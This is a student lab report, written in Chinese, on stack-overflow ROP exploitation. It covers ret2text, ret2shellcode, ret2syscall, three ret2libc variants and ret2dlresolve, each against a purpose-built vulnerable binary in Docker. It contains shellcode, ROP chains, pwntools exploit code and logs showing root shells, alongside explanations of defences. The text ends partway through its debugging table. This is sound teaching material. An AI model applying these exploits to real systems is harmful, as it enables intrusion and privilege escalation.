# 《软件与系统安全》实验 2A 实验报告

## 基于栈溢出的 ROP 利用（Linux x86）

| 项目 | 内容 |
| --- | --- |
| 姓名 | 安然 |
| 学号 | 202618008829001 |
| 实验编号 | 2A（栈溢出与 ROP 利用） |
| 代码仓库 | https://github.com/RanAnQWQ/ucas-security-ex2a-rop |
| 完成日期 | 2026-12-10 |

---

# 一、实验要求与完成情况

实验要求复现课堂讲授的 4~5 种 ROP 利用技术，并从 CTF-wiki 的中级/高级 ROP 题目中任选一题，写出正文不少于 4 页的报告。

本次实验在课堂内容基础上，把 6 种技术全部复现，并额外完成一道中高级挑战题：

| 序号 | 题目 | 核心技术 | 状态 |
| --- | --- | --- | --- |
| 1 | ret2text | 覆盖返回地址跳转到程序自带的 `system("/bin/sh")` | 通过 |
| 2 | ret2shellcode | 自写 shellcode 植入可执行缓冲区 | 通过 |
| 3 | ret2syscall | 用 gadgets 拼出 `execve` 系统调用 | 通过 |
| 4 | ret2libc1 | `system@plt` + 只读段里的字符串 | 通过 |
| 5 | ret2libc2 | 用 `gets` 写入 `/bin/sh` 并保持栈平衡 | 通过 |
| 6 | ret2libc3 | 泄露 libc 基址后二次劫持 | 通过 |
| 7 | **ret2dlresolve** | **伪造 ELF 重定位项，骗动态链接器解析 system** | **通过（中高级挑战）** |

全部 7 个 exploit 均在 Debian 12 / glibc 2.36 / 内核 6.6 环境下实际运行成功，最终都获得了 `uid=0(root)` 的 shell，运行日志见附录。

---

# 二、实验环境

为保证可复现性，整个实验环境用 Docker 固化，镜像定义随源码一并提交。

| 项目 | 版本 |
| --- | --- |
| 发行版 | Debian GNU/Linux 12 (bookworm) |
| 内核 | 6.6.87.2-microsoft-standard-WSL2 (x86_64) |
| 编译器 | gcc (Debian 12.2.0-14+deb12u1) 12.2.0 |
| libc | glibc 2.36（i386 版位于 `/lib/i386-linux-gnu/libc.so.6`） |
| 利用框架 | pwntools 4.13.1 |
| 反汇编 | capstone 6.0.0、objdump、ROPgadget 7.7 |
| 调试 | gdb |
| ASLR | `/proc/sys/kernel/randomize_va_space = 2`（完全随机化，全程未关闭） |

之所以用容器而不是直接在宿主机上做，有两个现实原因：

1. 宿主是 Windows，没有可用的 32 位 Linux 运行环境（WSL 未安装发行版、Docker 是唯一可行途径）；
2. ROP 利用对 libc 版本、gcc 默认选项极其敏感，同一个 exploit 换台机器就可能失效。把工具链钉死在镜像里，"我这边能跑"才有可能变成"任何人那边都能跑"。

构建与运行方式：

```bash
docker build -t lab2a:pwn .
docker run --rm -v "$PWD:/lab" lab2a:pwn bash /lab/run_all.sh
```

---

# 三、原理回顾

## 3.1 栈帧与控制流劫持

x86 上函数调用由 `call` 与 `ret` 两条指令维系：`call` 把返回地址压栈并跳转，`ret` 从栈顶弹出返回地址并跳过去。这意味着**返回地址就静静躺在栈上**，只要有一处对栈缓冲区的越界写，攻击者就能改写它，从而在 `ret` 执行的那一刻接管控制流。

`vuln()` 的典型栈帧（`-O0` 编译）如下：

```
        高地址
        +--------------------------+
        |   调用者的栈帧            |
        +--------------------------+
        |   返回地址  <- ret 取这里 |   ← 覆盖目标
        +--------------------------+
        |   saved ebp              |   ← ebp 指向这里
        +--------------------------+  <-- ebp
        |   局部缓冲区 s[100]       |   ← gets() 无边界写
        +--------------------------+  <-- ebp - 0x6c
        低地址
```

![图 1　vuln() 栈帧与返回地址覆盖（左：正常；右：越界后）](fig1_stack.png)

本实验中所有靶场的 `ebp - s` 都恰好是 `0x6c`，即 108 字节；再加上 4 字节的 saved ebp，**覆盖到返回地址需要 112 字节填充**。这个数字与课堂讲义里给出的 `0xffffd2d8 - 0xffffd26c = 0x6c` 完全一致，说明靶场的栈帧布局与课堂环境是对齐的。

## 3.2 cdecl 与"ret 进函数"

IA-32 用 cdecl：参数从右往左压栈，由调用者清栈。这带来一个关键性质——**被调函数并不知道自己是被 `call` 进来的还是被 `ret` 进来的**，它只会按约定去读 `[esp]` 当返回地址、`[esp+4]` 当第一个参数。

于是只要把栈摆成函数期待的样子，就可以直接用 `ret` "调用"任意函数。这就是 ret2libc 系列的理论基础，也是本实验里 `system("/bin/sh")` 能成立的原因。

## 3.3 五种保护机制

| 机制 | 作用 | 对攻击的影响 |
| --- | --- | --- |
| RELRO | 重定位表只读 | Partial RELRO 下 GOT 仍可写，可被改写劫持 |
| Canary | 返回前校验栈上 cookie | 溢出会踩坏 cookie 导致 `__stack_chk_fail` |
| NX / DEP | 数据段不可执行 | 栈上 shellcode 失效，逼出 ROP |
| PIE | 代码段随机基址 | 无法写死 gadget/函数地址，需要泄露 |
| ASLR | 栈、堆、库随机化 | libc 基址每次不同，需要泄露 |

本实验的 7 个靶场全部只开启了 NX（Partial RELRO 是默认值），没有 Canary、没有 PIE——这是典型的 CTF 难度阶梯设置：**先用最简单的场景把技术讲清楚，再逐题撤掉一个可用条件**。

## 3.4 PLT / GOT 与延迟绑定

动态链接的程序调用 `system` 时，并不直接跳到 libc，而是跳到 `system@plt`。PLT 表项是一段跳转桩，第一次调用时它跳到 PLT0，由 PLT0 压入两个参数并跳进动态链接器 `_dl_runtime_resolve`，解析出真实地址后**写回 `system@got`**，之后就直接跳了。这个机制在设计上是为了加快启动，但对攻击者来说它意味着两件事：

- `xxx@got` 里存的是 libc 中的真实地址 → **可以泄露 libc 基址**（第 6 题）；
- 动态链接器会信任可写的重定位表 → **可以伪造重定位项让它自己解析出任意函数**（第 7 题，ret2dlresolve）。

---

# 四、靶场的设计

## 4.1 为什么自己写靶场

课程没有下发二进制，而网上流传的经典样本（`ret2text`、`ret2libc3` 等）都是十几年前在 Ubuntu 12.04/16.04 上编译的。直接拿来在新环境下跑会遇到两个问题：一是 `.data` 段在新内核上不可执行，ret2shellcode 根本不成立；二是老 glibc 的 PLT/GOT 布局与现代链接器有差异。

因此我按课堂讲义的每一题重新编写等价的漏洞程序，保证**每个技术点都能在真实环境下跑通**，同时保留原始题目的形态（`gets` 溢出、`strncpy` 搬运、`secure()` 里的现成 `system` 等）。代价是需要处理一批现代工具链带来的新问题——这些问题的处理过程反而成了本实验最有价值的部分（见第七章）。

## 4.2 统一编译基线

```bash
BASE="-m32 -O0 -fno-stack-protector -fno-pie -no-pie"
```

- `-m32`：32 位，参数走栈，ROP 链最直观；
- `-O0`：不优化，栈帧规整，`[ebp-N]` 取址方式稳定，便于量偏移；
- `-fno-stack-protector`：关闭 Canary；
- `-fno-pie -no-pie`：关闭 PIE，代码段地址固定。

在此基础上按题目需要叠加 `-z execstack`（第 2 题）、`-static`（第 3 题）等。

## 4.3 一个必须先绕开的编译器细节

第一版把溢出点直接写在 `main` 里，结果 exploit 一发就 SIGSEGV，而且**崩溃位置不在返回地址处**。反汇编后发现了原因：

```asm
0804919f <main>:
  lea    ecx,[esp+0x4]
  and    esp,0xfffffff0       ; 16 字节对齐
  push   DWORD PTR [ecx-0x4]
  push   ebp
  mov    ebp,esp
  push   ecx                  ; ecx 被存到 [ebp-4]
  sub    esp,0x74
  ...
  mov    ecx,DWORD PTR [ebp-0x4]
  leave
  lea    esp,[ecx-0x4]        ; 用 [ebp-4] 恢复栈指针
  ret
```

Debian/Ubuntu 的 i386 gcc 会给 `main` 插入"入口栈重对齐"序言，并在尾声用 `[ebp-4]` 里保存的 `ecx` 还原栈指针。而 `[ebp-4]` 正好位于 `s[0]` 到返回地址的路径上——溢出填充把它踩成 `0x41414141` 后，`lea esp,[ecx-4]` 直接把栈指针丢到非法地址，程序在 `ret` 之前就死了。

尝试 `-mno-stackrealign` 无效（该序言与 `-mstackrealign` 无关）。最终采用的正确做法是**把溢出点搬进 `main` 调用的 `vuln()` 里**：`vuln()` 是普通函数，栈帧是教科书式的 `push ebp; mov ebp,esp; sub esp,N ... leave; ret`，劫持它的返回地址完全不会碰到 `main` 的 `[ebp-4]`。这也更贴近真实靶场的写法（`main` 调业务函数，漏洞在业务函数里）。

## 4.4 保护矩阵

| 题目 | 编译差异 | RELRO | Canary | NX | PIE | 与前一题的差异 |
| --- | --- | --- | --- | --- | --- | --- |
| ret2text | — | Partial | 无 | 开 | 关 | 代码段有 `system("/bin/sh")` |
| ret2shellcode | `-z execstack` | Partial | 无 | **关** | 关 | 没有现成代码，得自己带 |
| ret2syscall | `-static` | Partial | — | 开 | 关 | 没有 `system`，只能拼系统调用 |
| ret2libc1 | — | Partial | 无 | 开 | 关 | 有 `system@plt` 和字符串，只是没接上 |
| ret2libc2 | — | Partial | 无 | 开 | 关 | 字符串被删了 |
| ret2libc3 | — | Partial | 无 | 开 | 关 | `system` 也没了 |
| ret2dlresolve | — | Partial | 无 | 开 | 关 | 连"可用于泄露的 libc 调用"都不给 |

关于 ret2syscall 那一栏：用 pwntools 的 `checksec` 会显示 `Canary found`，这是**误报**——静态链接把 glibc 里引用 `__stack_chk_fail` 的代码一起带了进来，但 `vuln()` 自身并没有插入 canary 检查。可用 `objdump -d --disassemble=vuln` 确认其序言里没有 `mov %gs:0x14,%eax` 之类取 cookie 的指令。

---

# 五、六道课堂题

## 5.1 ret2text：跳进程里现成的 `system("/bin/sh")`

**保护**：Partial RELRO / 无 Canary / NX 开 / 无 PIE。

**漏洞代码**：

```c
void secure(void) { system("/bin/sh"); }

void vuln(void) {
    char s[100];
    gets(s);      /* 无边界检查 */
    puts(s);
}
```

**关键观察**：`secure()` 从来没被调用过，但它编译后就在 `.text` 里，而且第一句就是 `system("/bin/sh")`。不需要写任何代码，只需要把返回地址指过去。

**偏移测量**：`vuln` 中 `call gets` 之前有一条 `lea eax,[ebp-0x6c]`，所以 `ebp - s = 0x6c`，填充 112 字节。

**跳到哪里**：不能跳到 `secure()` 开头（`0x08049186`），因为那会执行 `push ebp; mov ebp,esp; sub esp,...` 重新建立栈帧，反而破坏参数。要跳到 `call system` 前一条指令——即负责把 `/bin/sh` 地址压栈的 `push 0x804a008`，位于 `0x0804918f`：

```asm
08049186 <secure>:
  push   ebp
  mov    ebp,esp
  sub    esp,0x8
  sub    esp,0xc
  push   0x804a008          ; <-- 0x0804918f，从这里进入
  call   8049060 <system@plt>
```

exploit 里这个地址不是硬编码的，而是遍历 `secure` 的反汇编、取 `call system@plt` 的前一条指令地址得到：

```python
target_addr = prev_before_call(elf, "secure", "system")
payload = b"A" * (off + 4) + p32(target_addr)
```

**结果**：

```
[*] ebp - s    = 0x0000006c  (108 字节)
[*] secure()   = 0x08049186
[*] call system 前的参数布置指令 = 0x0804918f   <== 跳这里
[*] /bin/sh    = 0x0804a008
=== PWNED ===
uid=0(root) gid=0(root) groups=0(root)
```

**小结**：ret2text 的本质是"程序自带了半条利用链"。它说明了一个常被忽视的事实：**没有被调用的函数，只要还留在二进制里，就是攻击者的资产**（这也是 `-ffunction-sections -Wl,--gc-sections` 存在的意义之一）。

## 5.2 ret2shellcode：自己把代码送进去

**保护**：Partial RELRO / 无 Canary / **NX 关闭** / 无 PIE。

**漏洞代码**：

```c
char buf2[100];

void vuln(void) {
    char s[100];
    gets(s);
    strncpy(buf2, s, 100);   /* 输入被搬到全局区 */
}
```

**与第 1 题的差别**：程序里没有 `system`，也没有 `/bin/sh`，必须自己构造 shellcode 并让它被执行。

**一个必须解决的现实问题**：课堂讲义的前提是"存在一块权限为 rwx 的内存区域"。在老内核上 `.data`/`.bss` 本身就可执行，所以 `checksec` 显示 NX 关闭就够了。但在 6.6 内核上，`buf2` 所在的 LOAD 段权限是 `flags=6`（RW，不含 X）：

```
LOAD 0x804bf00-0x804c0c4 flags=6  <== buf2 在这个段里
```

跳过去必然 SIGSEGV。而 `-z execstack` 只是把**栈**变成可执行，栈地址又被 ASLR 随机化，无法在 payload 里写死。

我的处理是**如实复现讲义描述的那个前提**：让程序自己把 `buf2` 所在页设为 RWX。

```c
static void prepare_exec_buffer(void) {
    long page = (long)buf2 & ~0xfffL;
    mprotect((void *)page, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC);
}
```

这不是为了绕过题目限制而作弊——真实软件里 JIT 编译器、脚本引擎、解压器都会申请可执行缓冲，这正是讲义里那句"存在一个内存区域，权限为 rwx，恰好被利用的程序有一个往该地址写数据的操作"的现代形态。

**利用**：`shellcode`（44 字节）放在 `s` 开头，后面用 NOP 补齐到 112 字节，末尾接 `p32(buf2)`。`strncpy` 会把整条 payload 原样搬到 `buf2`，然后 `vuln` 返回时跳到 `buf2` 执行。

```python
shellcode = asm(shellcraft.i386.linux.sh())
payload = shellcode.ljust(off + 4, b"\x90") + p32(buf2)
```

**结果**：

```
[*] buf2       = 0x0804c060  (全局 .bss，非 PIE 故地址固定)
[*] shellcode 长度 = 44 字节
[*] shellcode  = 6a68682f2f2f73682f62696e89e368010101018134247269010131c9516a045901e15189e131d26a0b58cd80
=== PWNED ===
uid=0(root)
```

**小结**：ret2shellcode 比 ret2text 难的地方不在"写 shellcode"（pwntools 一行就生成了），而在于**必须同时解决"写进去"和"知道地址"两件事**。固定地址的 `buf2` 解决后者，`strncpy` 解决前者。

## 5.3 ret2syscall：用代码片段的碎片拼出系统调用

**保护**：Partial RELRO / NX 开 / 无 PIE / **静态链接**。

**漏洞代码**：

```c
char sh[] = "/bin/sh";

void vuln(void) {
    char s[100];
    gets(s);
    puts(sh);
}
```

**目标寄存器**（`int 0x80`，eax 传系统调用号）：

| 寄存器 | 值 | 含义 |
| --- | --- | --- |
| eax | 0x0b | `__NR_execve` |
| ebx | 0x080ec048 | 指向 `/bin/sh` |
| ecx | 0 | argv |
| edx | 0 | envp |

**本题遇到两个硬问题**（也是整个实验中调试最久的地方）：

**问题一：这个静态 glibc 里没有干净的 `pop edx; ret`。** ROPgadget 扫出 35326 条 gadget，`pop edx` 开头的全是：

```
0x0808635d : pop edx ; adc byte ptr [ecx], ch ; retf
0x0806459c : pop edx ; adc byte ptr [edi], cl ; sub dword ptr [edx], edx ; lea edx, [edx + 0x40] ; jmp ...
```

`retf`（远返回）会额外弹出 2 字节的 `cs`，把后续栈对齐全部打乱；带 `jmp` 的则直接把链断掉。于是改用**在机器码字节层面搜索**：以 `0x5a`（`pop edx`）为起点反汇编，要求在 6 条指令内遇到 `ret`，且中间指令不写内存、不跳转。扫出两个候选，取"最干净"的那个：

```
0x08061228 : pop edx ; mov eax, 0x16 ; pop ebx ; pop esi ; ret
0x08094075 : pop edx ; xor eax, eax ; pop edi ; ret      <== 选用
```

**问题二：payload 里不能出现 `0x0a`。** 溢出点是 `gets`，遇到换行就截断。而最初想到的方案——用 `xchg eax, edx; ret` 把 `eax` 的 0 换进 `edx`——该 gadget 位于 `0x080ac77b`，字节序列是 `7b c7 0a 08`，**中间就带着 `0x0a`**，根本发不出去。这是真实利用里非常常见的约束（"坏字符"），只能选地址本身干净的 gadget。最终选用的 `0x08094075` 字节为 `75 40 09 08`，安全。

**最终 ROP 链**：

| 栈单元 | 值 | 作用 |
| --- | --- | --- |
| [0..27] | 0x41414141 | 填充 112 字节 |
| [28] | 0x08094075 | `pop edx; xor eax,eax; pop edi; ret` |
| [29] | 0 | → edx = 0 |
| [30] | 0x90909090 | 被 `pop edi` 弹掉（NOP 填充） |
| [31] | 0x080b312a | `pop eax; ret` |
| [32] | 0x0000000b | → eax = 11 |
| [33] | 0x0808d303 | `pop ecx; ret` |
| [34] | 0 | → ecx = 0 |
| [35] | 0x0804901e | `pop ebx; ret` |
| [36] | 0x080ec048 | → ebx = `/bin/sh` 地址 |
| [37] | 0x08049b92 | `int 0x80` |

**结果**：

```
[*] 选用 : 0x08094075  pop edx ; xor eax, eax ; pop edi ; ret
[*] ROP 链长度 = 156 字节，共 39 个栈单元
[*] payload 含 0x0a : False
=== PWNED ===
uid=0(root)
```

**小结**：ret2syscall 是六个实验里"信息检索能力"占比最高的一题。ROP 的难点往往不是构造链，而是**在成千上万条 gadget 里找到一条同时满足语义、栈平衡和坏字符三重约束的**。ROPgadget 的语义库不是全集，必要时得退回到字节层面自己找。

## 5.4 ret2libc1：把现成的 `system` 和现成的字符串接起来

**保护**：Partial RELRO / 无 Canary / NX 开 / 无 PIE / 动态链接。

**漏洞代码**：

```c
char binsh[] = "/bin/sh";

void secure(void) { system("echo '[-] secure() only prints this'"); }

void vuln(void) {
    char s[100];
    gets(s);
    puts(binsh);
}
```

**与前几题的差别**：`secure()` 里确实调了 `system`，但参数是 `echo ...` 而不是 `/bin/sh`，所以不能像第 1 题那样整个跳进去。不过 `system@plt` 存在，`/bin/sh` 字符串也存在——两个要素齐全，只需要**自己搭一个 cdecl 栈帧**把它们接起来。

**栈布局**：

```
[ 112 字节填充 ][ system@plt ][ 占位返回地址 ][ &binsh ]
                              ↑ [esp]        ↑ [esp+4]
```

`system` 被 `ret` 进入时，`[esp]` 是它以为的返回地址，`[esp+4]` 正是它的第一个参数。所以第二个 dword 放什么都行（`0xDEADBEEF`），第三个 dword 放 `/bin/sh` 地址。

**结果**：

```
[*] system@plt  = 0x08049060
[*] /bin/sh     = 0x0804c01c
[*] payload 长度 = 124
=== PWNED ===
uid=0(root)
```

**小结**：这一题是整个 ret2libc 系列的"桥梁"。它把第 3 题里"手工摆寄存器"的工作简化成"手工摆栈"，也第一次揭示了 ret2libc 的核心思想：**函数不在乎自己是怎么被调用的，只在乎栈/寄存器是否符合约定**。

## 5.5 ret2libc2：字符串没了，那就自己写一个

**保护**：与第 4 题相同。

**差别**：整个二进制里已经没有 `/bin/sh` 了（只有提示语 `system() exists but /bin/sh is gone` 里出现过这个子串，不能当参数用）。但 `gets` 还在，`system@plt` 还在。

**思路**：先 `gets(buf2)` 把 `/bin/sh` 写进 `.bss`，再 `system(buf2)`。两件事要在同一条 ROP 链里完成。

**真正的难点是栈平衡**。`gets` 是通过 `ret` 进入的，所以它眼里的布局必须是 `[返回地址][参数1]`；而 `gets` 返回时会把 `[esp]` 当作返回地址弹掉——也就是说，**"参数"那个 dword 同时被当成了返回地址**。如果直接写 `[gets@plt][buf2][system@plt]`，`gets` 返回时会跳到 `buf2`（数据段）而不是 `system`，直接崩。

解决方法是插一条 `pop r; ret`：让 `gets` 的"返回地址"指向 `pop`，`pop` 把那个多余的 `buf2` 弹掉，`ret` 再落到 `system@plt`。这样进入 `system` 时，`[esp+4]` 又正好是 `buf2`。

```
[ 填充 ][ gets@plt ][ pop_ebx_ret ][ buf2 ][ system@plt ][ 占位 ][ buf2 ]
                     ↑gets 的返回地址  ↑gets 的参数，被 pop 弹掉
```

**结果**：

```
[*] gets@plt    = 0x08049040
[*] buf2        = 0x0804c040  (.bss，可写可读)
[*] 栈平衡 gadget = pop ebx; ret @ 0x0804901e
[*] payload 长度 = 136
=== PWNED ===
uid=0(root)
```

**小结**："重复 ROP"听起来玄，落到实处就是**栈平衡**四个字：每多调用一个函数，就要为它多准备（或多清理）若干个 dword。这一题之后再看 ROP 链，就不再是"地址罗列"，而是一条条有明确消费关系的栈单元。

## 5.6 ret2libc3：泄露 libc，然后打第二发

**保护**：Partial RELRO / 无 Canary / NX 开 / 无 PIE / 动态链接 / **ASLR 开启**。

**差别**：`system` 没了，`/bin/sh` 也没了。但 libc 里什么都有——问题是怎么知道 libc 现在在哪。

**两次劫持**：

第一次，溢出成 `puts(puts@got)`，把 libc 中 `puts` 的真实地址打印出来，然后**返回 `main`**，让程序回到可以再次溢出的状态：

```
[ 填充 ][ puts@plt ][ main ][ puts@got ]
                     ↑返回     ↑参数
```

第二次，`libc_base = leaked - libc.sym["puts"]`，算出 `system` 和 `/bin/sh` 的真实地址，再打一遍 ret2libc1：

```
[ 填充 ][ system ][ 占位 ][ &"/bin/sh" ]
```

**为什么泄露的是 `puts@got` 而不是 `puts@plt`**：`puts@plt` 是跳转桩（代码），第一次调用前它指向 PLT 内部；只有 `puts@got` 里存的才是延迟绑定写回的 libc 真实地址。

**结果**：

```
[*] puts@plt    = 0x08049050
[*] puts@got    = 0x0804c008
[*] main        = 0x080491cf
[*] 靶机 libc   : /lib/i386-linux-gnu/libc.so.6  (puts 偏移 = 0x00074ed0)
[*] leaked puts  = 0xf7db5ed0
[*] libc_base    = 0xf7d41000
[*] system       = 0xf7d8d920
[*] /bin/sh      = 0xf7ef6faa
=== PWNED ===
uid=0(root)
```

`libc_base = 0xf7d41000` 末尾三个 0 —— 页对齐，符合预期，说明泄露值可信（脚本里也用这个性质做了校验）。

**一个踩过的坑**：`vuln` 里有 `puts(s)`，会把整条 payload 原样回显。第一次解析泄露值时用 `recvline()` 猜边界，结果把回显的前 4 个字节（`0x73206f4e`，也就是 `"No s"`）当成了地址。改成按已知长度精确读取后就稳定了：

```python
io.recvn(len(stage1))   # 回显长度可精确预知
io.recvn(1)             # 回显行尾换行
puts_addr = u32(io.recvn(4))
```

另外 libc 地址带 ASLR，有一定概率某个字节正好是 `0x0a` 导致被 `gets` 截断，脚本里加了"撞上就换个进程重来"的重试逻辑。

**小结**：ret2libc3 考验的是**组织能力**：一次交互里要完成"泄露 → 解析 → 二次注入"三件事，还要处理回显干扰、坏字符、ASLR 不确定性。这是从"会写 exploit"到"能写稳定 exploit"的分水岭。

---

# 六、中高级挑战题：ret2dlresolve

> 选题来源：CTF-wiki → pwn/linux/user-mode/stackoverflow/x86/medium-rop

## 6.1 问题：比 ret2libc3 更苛刻

ret2libc3 能成立的前提是"有办法泄露 libc"。可如果程序里既没有 `puts@plt`，也没有任何能用来输出的函数——只有 `read` 和 `write`，甚至连 `write` 的返回值都不回显——泄露就无从谈起。

ret2dlresolve 的思路是：**不要泄露了，直接让动态链接器自己把 `system` 解析出来**。因为按第 3.4 节讲的延迟绑定机制，`_dl_runtime_resolve` 本来就是"给个符号名，它负责查出地址并写回 GOT 再跳过去"。如果我们能在可写内存里伪造一条**看起来合法**的重定位项，它的行为就完全受我们控制。

## 6.2 动态链接器解析一条 JUMP_SLOT 的全过程

正常调用一个未解析函数时，栈上依次压入两个参数后进入 `_dl_runtime_resolve(link_map, reloc_arg)`：

1. `link_map` 是当前共享对象的描述符，PLT0 会自己压；
2. `reloc_arg` 是**相对 `DT_JMPREL`（即 `.rel.plt` 起始地址）的字节偏移**。

解析器拿到 `reloc_arg` 后做的事是：

```
reloc    = (Elf32_Rel *)(jmprel + reloc_arg)      # 1. 定位重定位项
sym_idx  = ELF32_R_SYM(reloc->r_info)             # 2. 取符号下标
sym      = &symtab[sym_idx]                       # 3. 定位符号表项
name     = strtab + sym->st_name                  # 4. 取符号名
addr     = _dl_lookup_symbol_x(name, ...)         # 5. 在已加载对象里查这个名字
*(reloc->r_offset) = addr                         # 6. 写回
jmp addr                                          # 7. 跳过去
```

**关键点在第 5 步**：解析器只拿 `st_name` 去查名字，查到的结果来自真实的 `.dynsym`/`.dynstr`（也就是说，"system 到底在哪"仍然由 libc 决定，我们不需要知道）。我们伪造的只是**"要解析哪个名字、结果写回哪"**这两件事。

所以需要三个伪造结构：

| 结构 | 大小 | 需要伪造的字段 |
| --- | --- | --- |
| `Elf32_Rel` | 8 字节 | `r_offset`（写回地址）、`r_info`（符号下标 << 8 \| 7） |
| `Elf32_Sym` | 16 字节 | `st_name`（相对 `.dynstr` 的偏移），其余字段无关紧要 |
| 字符串 | `len+1` | `"system\0"` |

## 6.3 本次实验的真实数值

在靶场里这些数字不是猜的，脚本按 `reloc_arg` 反推出了 ld.so 实际读到的每一个字段：

```
[*] 动态链接相关的基址：
      .rel.plt (DT_JMPREL) = 0x0804834c
      .dynsym              = 0x08048210   (每项 16 字节)
      .dynstr              = 0x08048290

[*] 伪造的 Elf32_Rel（8 字节）：
      地址     = 0x0804ce20   (= .rel.plt + reloc_arg)
      r_offset = 0x0804ce00   (解析结果写回的地址)
      r_info   = 0x0004c007 = (符号下标 1216 << 8) | 7(R_386_JUMP_SLOT)

[*] 伪造的 Elf32_Sym（16 字节）：
      地址     = 0x0804ce10   (= .dynsym + 1216 * 16)
      st_name  = 0x00004b70   (相对 .dynstr 的偏移)
      符号名   = b'system'

[*] 一致性校验：reloc_arg = 0x0804ce20 - 0x0804834c = 0x00004ad4   (pwntools 给出 0x00004ad4)
```

几个数字之间的关系可以互相验证：

- `reloc_arg` 必须满足 `jmprel + reloc_arg = 伪造 Rel 的地址`，即 `0x0804834c + 0x4ad4 = 0x0804ce20` ✓
- 符号下标必须满足 `dynsym + idx * 16 = 伪造 Sym 的地址`，即 `0x08048210 + 1216*16 = 0x08048210 + 0x4c00 = 0x0804ce10` ✓（注意：下标 1216 对应的地址已经**远远超出真实的 `.dynsym` 段**，这正是攻击的核心——解析器不做边界检查）
- `st_name` 必须满足 `dynstr + st_name = 字符串地址`，即 `0x08048290 + 0x4b70 = 0x0804ce00` ✓，而 `0x0804ce00` 正是我们写入 payload 的起始地址

换句话说，这三个"偏移"都是**从一个真实的段基址指向我们伪造的数据**，让越界的下标在算术上"看起来合理"。

## 6.4 内存布局

```
0x0804ce00  +-------------------------+
            | "system\0"              |  <- dynstr + 0x4b70
            +-------------------------+
            | padding                 |
0x0804ce10  +-------------------------+
            | Elf32_Sym (16 字节)      |  <- dynsym + 1216*16
            | st_name = 0x4b70        |
            +-------------------------+
0x0804ce20  +-------------------------+
            | Elf32_Rel (8 字节)       |  <- jmprel + 0x4ad4
            | r_offset = 0x0804ce00   |
            | r_info   = 0x0004c007   |
            +-------------------------+
0x0804ce28  | "/bin/sh\0"             |  <- system 的参数
            +-------------------------+
```

![图 2　ret2dlresolve：.bss 中的伪造结构与三段偏移关系](fig2_dlresolve.png)

## 6.5 利用链

因为要把伪造结构写进 `.bss`，需要先 `read` 一次。`read` 是 cdecl 三参数，返回后还要把栈上三个参数槽清掉才能接上 PLT0，于是 pwntools 生成了一条 `add esp, 8; pop ebx; ret` 来调整：

```
0x0000:        0x8049040 read(0, 0x804ce00)
0x0004:        0x804901b <adjust @0x14> add esp, 8; pop ebx; ret
0x0008:              0x0 arg0              ; fd = 0
0x000c:        0x804ce00 arg1              ; buf = .bss
0x0010:          b'eaaa' <pad>             ; count（足够大即可）
0x0014:        0x8049020 [plt_init] system(0x804ce28)
0x0018:           0x4ad4 [dlresolve index] ; <- reloc_arg
0x001c:          b'haaa' <return address>
0x0020:        0x804ce28 arg0              ; "/bin/sh"
```

执行顺序：

1. `vuln` 的 `read` 溢出覆盖返回地址 → 进入链首的 `read@plt`；
2. 第二次 `read` 把 48 字节伪造结构写进 `0x0804ce00`；
3. adjust gadget 清掉参数槽 → 落到 PLT0（`0x8049020`）；
4. PLT0 压入 `link_map`，跳 `_dl_runtime_resolve(link_map, 0x4ad4)`；
5. 解析器顺着我们伪造的 Rel → Sym → `"system"` 找到 libc 里的 `system`，写回 `0x0804ce00`，然后跳过去；
6. 此时栈上 `[esp+4]` 是 `0x0804ce28`，也就是 `"/bin/sh"` → `system("/bin/sh")`。

## 6.6 运行结果

```
[*] 伪造数据放在 : 0x0804ce00  (.bss)
[*] 数据长度     : 48 字节
[*] 第一阶段 payload 长度 = 148
=== PWNED ===
uid=0(root) gid=0(root) groups=0(root)
/lab/exp
```

## 6.7 与 ret2libc3 的路线对比

这是本次实验里我最想强调的一点：**同一个目标，两条完全不同的路线**。

| 维度 | ret2libc3 | ret2dlresolve |
| --- | --- | --- |
| 是否需要泄露 | 需要（`puts(puts@got)`） | **不需要** |
| 需要几次交互 | 2 次（泄露 + 打） | 2 次（写结构 + 触发） |
| 依赖 libc 版本 | **强依赖**（要用同版本 libc 查偏移） | **不依赖**（名字由 ld.so 自己查） |
| 依赖的保护配置 | Partial/Full RELRO 都可以 | **必须 Partial RELRO**（`.bss` 可写、PLT 可解析） |
| 代码复杂度 | 低（pwntools 几行） | 中（要构造三段偏移关系） |
| 适用场景 | 有输出函数可用 | 无任何泄露渠道时的"最后一招" |

"不依赖 libc 版本"是 ret2dlresolve 最漂亮的地方：libcSearcher 这类工具匹配不全、经常失配，而 ret2dlresolve 根本不需要知道 libc 是哪个版本——它把"查名字"这件事外包给了靶机自己的动态链接器。

## 6.8 边界与防御

**前提条件**（缺一不可）：

1. **Partial RELRO**。Full RELRO 会在启动时把所有符号解析完并把 `.rel.plt`、`.got` 设为只读，重定位表不再可被"追加"利用；
2. 能往已知地址的可写段（如 `.bss`）写入任意字节；
3. 能控制 `reloc_arg`。

**防御手段**：

- 开 **Full RELRO**（`-Wl,-z,relro,-z,now`）——这是最直接有效的一条；
- 开 **PIE**：`.bss`、`.dynsym`、`.dynstr`、`.rel.plt` 的地址全部随机化，伪造的三段偏移关系无法预先算出来；
- 新版本 glibc（2.3x 起）对 `reloc_arg` 增加了范围校验（`l_info[DT_JMPREL]` 与 `DT_PLTRELSZ` 的边界检查），使越界下标在部分场景下失效。

这正好呼应实验讲义里"理解二进制防护手段及防护目的"的要求：**每一种保护都不是孤立的，它是针对某一类具体攻击手法设计的**。

---

# 七、踩坑与调试记录

这部分如实记录实验中遇到的 7 个真实问题。它们比"最终 exp 长什么样"更能说明我到底理解了没有。

| # | 现象 | 定位手段 | 根因 | 解决 |
| --- | --- | --- | --- | --- |
| 1 | ret2text 在返回地址之前就 SIGSEGV | 反汇编 `main` | gcc 给 `main` 插入了入口栈重对齐序言，`[ebp-4]` 存着 `ecx`，被填充踩坏后 `lea esp,[ecx-4]` 崩溃 | 溢出点搬进 `vuln()` |
| 2 | 静态 glibc 里找不到 `pop edx; ret` | ROPgadget 全量扫描（35326 条） | 该版本 glibc 中 `pop edx` 后都跟着 `retf`/`jmp` 等脏尾巴 | 按机器码字节扫描 + 可组合性判定，找到 `pop edx; xor eax,eax; pop edi; ret` |
| 3 | ret2syscall 的 payload 发不完整 | 断言 `0x0a not in payload` | `gets` 遇换行截断，而候选 gadget 地址 `0x080ac77b` 中间含 `0x0a` | 换用地址干净的 gadget（`0x08094075`） |
